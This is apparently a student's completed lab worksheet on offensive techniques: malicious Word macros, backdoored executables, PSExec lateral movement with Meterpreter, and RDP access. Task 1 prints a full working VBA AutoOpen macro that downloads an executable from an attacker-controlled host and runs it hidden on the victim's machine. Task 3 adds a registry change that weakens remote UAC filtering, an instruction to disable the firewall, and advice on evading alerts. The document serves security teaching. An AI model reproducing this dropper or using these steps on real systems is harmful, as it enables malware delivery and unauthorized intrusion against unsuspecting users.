# Task 1: Creating a malicious Macro

First, Microsoft Word and Metasploit Framework must be installed on your system.

(Installation Proof)

Then, Open Word and navigate to View > Macros > View Macros,

(Screenshot of Macro Tab)

Select "AutoOpen" and paste the provided macro code, replacing the placeholder IP address (YOUR_ACTUAL_IP) with the IP address of your attack VM.

Then, set up the Metasploit listener to receive the connection from the victim. make sure the correct payload/payload arch is selected, and that all necessary ports have been opened on your attacking computer. 

When this is done, for the purpose of the lab, click the Play button in the VBA editor to simulate the victim opening the Word file.


(Replace with video of Macro paste, Executing, Meterpreter)
```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://YOUR_ACTUAL_IP:PORT/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```
(Mitre attack ID)

**Why is the "AutoOpen" macro name significant?**

It makes a macro open automatically when Word opens to that workbook. This allows for a victim to not have to run the macro manually themselves in order to be compromised.

**What defensive measures can organizations implement to block macro-based attacks?**

One could use group policy to block macros from running in Office files downloaded from insecure places like the internet or email attachments. 


***

# Task 2: Backdooring Executables

(Video with the Metasploit commands used to embed the payload, the Meterpreter session being established when executing the backdoored program, the original program still functions correctly, and an explanation of how this technique achieves persistence and evasion, and the MITRE ATT&CK technique ID.)

**Why is it difficult for antivirus software to detect backdoored executables?**
 
Threat actors can obfuscate the fingerprints of a malicious program to fool antiviruses, even if the program is blacklisted normally. Static analysis engines can only see the wrapper and not the instructions. It can also blend with normal network traffic by using standard ports like HTTPS. This makes it hard for an antivirus to isolate only the malicious packets.

**How could an attacker distribute a backdoored executable at scale?**

Supply chain attacks can allow attackers to distribute a compromised executable to every endpoint that that supply chain would supply. These are things like software update servers, or poisoning development pipelines.

**What is the risk of using unsigned or unverified software from third-party sources?**

The risk is exactly that it is unverified, the file hash could be different from the original developer's secure file, meaning that it has been compromised or changed in some way. With signed software a mathematical algorithm calculates and verifies the identity of a file based on its contents.

# Task 3: Lateral Movement with PSExec

Configure your Windows 10 system to allow PSExec by adding the required registry key:

REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f

The firewall must be disabled on the target VM for this exercise.

Search for and configure the PSExec module in Metasploit
(SC)
Set all required options (RHOST, SMBUSER, SMBPASS) and verify with show options
(SC)
Use a Meterpreter payload: windows/x64/meterpreter/reverse_https
(SC)
Use a non-default port (not 4444) to avoid triggering common alerts
(SC)
Execute the module and verify the Meterpreter session is established
(SC)
Run getuid to confirm your user security context
(SC)

## Execute the following enumeration commands in Meterpreter and document each:

For each: 

(1) the exact command you ran, 
(2) a video clip of YOUR enumeration executions, 
(3) an explanation paragraph describing what the output reveals to an attacker
(4) the MITRE ATT&CK technique ID. Also submit: a video of the PSExec module execution establishing the session, and a video of the screenshare module showing the Windows 10 desktop. 

ipconfig
sysinfo
ps
netstat -an
5 additional enumeration commands

**Why would you use reverse_https instead of reverse_tcp?**

**Why is using a non-default port important for operational security?**

**Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why?**

**How does the getuid output confirm the stolen credential attack was successful?**

# Task 4: RDP as Initial Access

Enable Remote Desktop on your Windows 10 VM through System Properties or Group Policy

Verify RDP is listening on port 3389 using the command below on Windows 10: 

netstat -an | findstr 3389

If no output, double-check that you enabled RDP.

Steps:

From your attack VM, use xfreerdp3 or equivalent RDP client to connect to the Windows 10 VM. Then, authenticate using champuser credentials. Verify successful connection by viewing the Windows desktop remotely.

(1) a video of the RDP client connection command from the attack VM through to the desktop appearing with a brief exploration of the remote desktop to prove interactive access, 

(2) an explanation of how RDP is used by threat actors for initial access and lateral movement, 

(3) the MITRE ATT&CK technique ID. 

Questions to Answer:

**How does an RDP session differ from a Meterpreter session in terms of attacker capabilities?**


**Why is RDP a preferred method for attackers who want to interact with a graphical environment?**


**What network monitoring indicators would suggest unauthorized RDP access?**


**How can organizations restrict RDP access to reduce the attack surface?**



